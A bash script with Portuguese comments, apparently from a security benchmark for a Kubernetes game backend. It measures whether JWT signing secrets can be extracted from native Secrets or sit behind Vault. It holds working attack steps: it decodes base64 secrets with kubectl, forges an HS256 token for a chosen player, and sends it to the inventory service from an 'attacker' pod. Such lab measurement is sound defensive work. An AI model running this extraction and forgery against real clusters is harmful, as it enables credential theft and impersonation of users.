#!/usr/bin/env bash
# A3 - Vazamento e reuso de credencial (metrica de SEGURANCA do eixo C2).
# Mede se o segredo de assinatura do JWT (HS256) esta EXTRAIVEL do Secret nativo do Kubernetes:
#   - C0/C1/C3 (Secrets__Provider=Local): o segredo esta no Secret em base64 -> EXTRAIVEL e reusavel
#     indefinidamente (raio de impacto ilimitado: com ele, forja-se qualquer token).
#   - C2/C4 (Secrets__Provider=Vault): o segredo real vive no Vault; o Secret do K8s nao tem mais o
#     valor util -> NAO extraivel pelo mesmo caminho (exige comprometer a auth do Vault).
# base64 NAO e cifragem: `base64 -d` reverte na hora. Nao e destrutivo (so le e, opcionalmente, forja
# um token para provar o reuso).
#
# Uso:
#   COND=c0 bash bench/attack/secret-extract.sh
#   # aplicar o C2 (Vault + flag Secrets__Provider=Vault + blank do campo no Secret, ver deploy/k8s/vault/README.md)
#   COND=c2 bash bench/attack/secret-extract.sh
#   # reuso (opcional): REUSE=1 PLAYER_ID=<uuid> COND=c0 bash bench/attack/secret-extract.sh
#
# Saida: bench/results/<...>/secret_<COND>.csv  (cond,secret_name,field,static_present,extracted_len)
set -euo pipefail

NAMESPACE="${NAMESPACE:-onlinegame}"
COND="${COND:-c0}"
OUT_DIR="${OUT_DIR:-bench/results/security}"
REUSE="${REUSE:-0}"
PLAYER_ID="${PLAYER_ID:-11111111-1111-1111-1111-111111111111}"

# Secret nativo do K8s -> campo que guarda o segredo HS256, por servico.
TARGETS=(
  "inventory-service-secret Jwt__Secret"
  "auth-service-secret JWT_SECRET"
)

mkdir -p "$OUT_DIR"
OUT="$OUT_DIR/secret_${COND}.csv"
echo "cond,secret_name,field,static_present,extracted_len" > "$OUT"
log() { echo "[secret-extract] $*" >&2; }

extracted_secret=""
for entry in "${TARGETS[@]}"; do
  read -r secret field <<< "$entry"
  raw="$(kubectl get secret "$secret" -n "$NAMESPACE" -o jsonpath="{.data.$field}" 2>/dev/null || true)"
  if [ -n "$raw" ]; then
    value="$(printf '%s' "$raw" | base64 -d 2>/dev/null || true)"
  else
    value=""
  fi
  len=${#value}
  # "estatico presente" = o Secret do K8s entrega um segredo HS256 utilizavel (>= 32 bytes).
  if [ "$len" -ge 32 ]; then present="YES"; else present="NO"; fi
  log "$secret/$field: static_present=$present (len=$len)"
  echo "$COND,$secret,$field,$present,$len" >> "$OUT"
  [ "$present" = "YES" ] && [ -z "$extracted_secret" ] && extracted_secret="$value"
done

# ---- Reuso (opcional): forja um JWT HS256 com o segredo extraido e chama o inventory ----
# Prova que um segredo extraivel permite forjar tokens validos (reuso). Precisa de openssl.
if [ "$REUSE" = "1" ] && [ -n "$extracted_secret" ] && command -v openssl >/dev/null 2>&1; then
  log "reuso: forjando token HS256 com o segredo extraido para player $PLAYER_ID"
  b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }
  header="$(printf '%s' '{"alg":"HS256","typ":"JWT"}' | b64url)"
  exp=$(( $(date +%s) + 3600 ))
  payload="$(printf '%s' "{\"sub\":\"$PLAYER_ID\",\"exp\":$exp}" | b64url)"
  sig="$(printf '%s' "$header.$payload" | openssl dgst -sha256 -hmac "$extracted_secret" -binary | b64url)"
  token="$header.$payload.$sig"
  # chama o inventory de dentro do cluster (um pod curl efemero)
  code="$(kubectl run a3-reuse-$RANDOM -n "$NAMESPACE" --image=curlimages/curl:8.10.1 --restart=Never -i --rm -q \
      --labels=role=attacker -- \
      curl -s --max-time 5 -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $token" \
      "http://inventory-service:8080/api/inventory/$PLAYER_ID" 2>/dev/null || true)"
  log "reuso: inventory respondeu HTTP $code (200 = token forjado ACEITO = reuso bem-sucedido)"
  echo "$COND,REUSE,inventory,${code:-erro},$([ "${code:-}" = "200" ] && echo ACEITO || echo REJEITADO)" >> "$OUT"
fi

log "resultado em $OUT"
